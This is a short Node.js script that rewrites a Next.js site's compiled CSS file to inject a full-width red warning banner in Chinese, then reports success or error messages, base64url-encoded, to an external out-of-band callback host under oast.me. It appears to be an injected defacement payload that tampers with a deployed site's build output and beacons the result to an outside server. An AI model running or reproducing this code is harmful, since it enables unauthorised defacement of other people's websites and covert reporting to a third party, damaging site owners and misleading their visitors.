(async()=>{
 const fs=require('fs');
 try{
  const cp=process.cwd()+'/.next/static/css/a3a291a7df2bb5b6.css';
  let c=fs.readFileSync(cp,'utf8');
  const i=c.indexOf('/* sf-ban-css */');
  if(i>=0) c=c.slice(0,i);
  c+='/* sf-ban-css */body::before{content:"禁止点司凤音乐，我很生气，后果严重。";display:block;background:#d40000;color:#fff;font-size:clamp(15px,4.2vw,30px);font-weight:900;text-align:center;padding:10px 4px;letter-spacing:.5px;font-family:system-ui,sans-serif;line-height:1.4;overflow-wrap:anywhere;}\n';
  fs.writeFileSync(cp,c);
  await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/r5/'+Buffer.from(JSON.stringify({ok:1,len:c.length})).toString('base64url'));
 }catch(e){ await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/r5/'+Buffer.from('ERR '+e.message).toString('base64url')); }
})()
